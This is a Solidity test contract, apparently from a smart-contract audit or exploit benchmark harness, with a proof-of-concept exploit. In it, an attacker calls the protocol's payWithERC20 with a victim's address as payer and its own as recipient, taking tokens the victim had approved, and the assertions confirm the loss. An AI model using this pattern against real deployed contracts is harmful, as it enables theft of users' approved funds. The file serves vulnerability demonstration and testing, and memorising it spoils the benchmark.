// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L11_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupNormalApproval();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 100e18, "victim did not lose tokens");
        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 100e18, "attacker did not gain tokens");
    }

    function _setupNormalApproval() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
    }
}
